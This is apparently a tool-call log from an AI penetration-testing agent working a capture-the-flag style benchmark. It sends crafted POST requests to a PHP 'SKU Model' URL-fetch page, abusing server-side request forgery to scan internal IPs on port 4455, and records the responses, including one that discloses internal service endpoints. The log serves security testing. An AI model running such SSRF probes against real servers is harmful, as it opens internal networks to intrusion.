<b>Warning</b>:  file_get_contents(http://172.18.0.1:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </
Regexp Match [Connection refused|Invalid port|SKU Model Service|flag\{|404 Not Found|failed to open stream]:
   7 | Content-Length: 746
   8 | 
   9 | <br />
  10 > <b>Warning</b>:  file_get_contents(http://172.18.0.1:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
                                                                                            ^~~~~~~~~~~~~~~~~~~                                                          
  11 | <!DOCTYPE html>
  12 | <html>
  13 | <head>


--- Request #24 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 1140 bytes
Duration: 46ms
request #24 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 37

url=http%3A%2F%2F172.18.0.2%3A4455%2F
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3102084233.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:58:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1140

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.2:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        
Regexp Match [Connection refused|Invalid port|SKU Model Service|flag\{|404 Not Found|failed to open stream]:
  24 | <p><a href="index.php">Back</a></p>
  25 |             <h2>Fetched SKU Model</h2>
  26 |         <div>
  27 >             SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
                    ^~~~~~~~~~~~~~~~~~                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    
  28 |         </div>
  29 |     
  30 | 


--- Request #25 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 746 bytes
Duration: 25ms
request #25 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 37

url=http%3A%2F%2F172.18.0.3%3A4455%2F
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3688673461.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:58:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 746

<br />
<b>Warning</b>:  file_get_contents(http://172.18.0.3:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.3:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </
Regexp Match [Connection refused|Invalid port|SKU Model Service|flag\{|404 Not Found|failed to open stream]:
   7 | Content-Length: 746
   8 | 
   9 | <br />
  10 > <b>Warning</b>:  file_get_contents(http://172.18.0.3:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
                                                                                            ^~~~~~~~~~~~~~~~~~~                                                          
  11 | <!DOCTYPE html>
  12 | <html>
  13 | <head>


--- Request #26 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 746 bytes
Duration: 28ms
request #26 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 37

url=http%3A%2F%2F172.17.0.1%3A4455%2F
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1556472674.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:58:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 746

<br />
<b>Warning</b>:  file_get_contents(http://172.17.0.1:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.17.0.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </
Regexp Match [Connection refused|Invalid port|SKU Model Service|flag\{|404 Not Found|failed to open stream]:
   7 | Content-Length: 746
   8 | 
   9 | <br />
  10 > <b>Warning</b>:  file_get_contents(http://172.17.0.1:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
                                                                                            ^~~~~~~~~~~~~~~~~~~                                                          
  11 | <!DOCTYPE html>
  12 | <html>
  13 | <head>


--- Request #27 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: <nil>
Size: 0 bytes
Duration: 10002ms
request #27 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 37

url=http%3A%2F%2F172.17.0.2%3A4455%2F
Transport error: read first byte failed: read tcp 127.0.0.1:36126->127.0.0.1:8081: i/o timeout

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /sku_url.php | 200 | 1138 | 35ms | 
2 | /sku_url.php | 200 | 732 | 43ms | 
3 | /sku_url.php | 200 | 960 | 29ms | 
4 | /sku_url.php | 200 | 966 | 41ms | 
5 | /sku_url.php | 200 | 966 | 21ms | 
6 | /sku_url.php | 200 | 982 | 34ms | 
7 | /sku_url.php | 200 | 962 | 22ms | 
8 | /sku_url.php | 200 | 970 | 26ms | 
9 | /sku_url.php | 200 | 962 | 27ms | 
10 | /sku_url.php | 200 | 966 | 195ms | 
11 | /sku_url.php | 200 | 964 | 34ms | 
12 | /sku_url.php | 200 | 966 | 29ms | 
13 | /sku_url.php | 200 | 966 | 21ms | 
14 | /sku_url.php | 200 | 962 | 194ms | 
15 | /sku_url.php | 200 | 970 | 30ms | 
16 | /sku_url.php | 200 | 972 | 29ms | 
17 | /sku_url.php | 200 | 966 | 202ms | 
18 | /sku_url.php | 200 | 990 | 246ms | 
19 | /sku_url.php | 200 | 968 | 189ms | 
20 | /sku_url.php | 200 | 974 | 35ms | 
21 | /sku_url.php | 200 | 567 | 35ms | 
22 | /sku_url.php | 200 | 1139 | 45ms | 
23 | /sku_url.php | 200 | 746 | 26ms | 
24 | /sku_url.php | 200 | 1140 | 46ms | 
25 | /sku_url.php | 200 | 746 | 25ms | 
26 | /sku_url.php | 200 | 746 | 28ms | 
27 | /sku_url.php | ERROR | 0 | 10002ms | 

[info] multi-packet summary: requests=27, sent=27, responses=26, filtered=0, errors=1, status=map[200:26]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/aispace/1_session_20261206_e1a93/task_plan-task05f3e484-93b7-4215-b402-f91826a9b6fe_内网_4455_主机与服务枚举/tool_calls/1_do_http_request_enumerate_4455_hosts_round1/manifest.json)
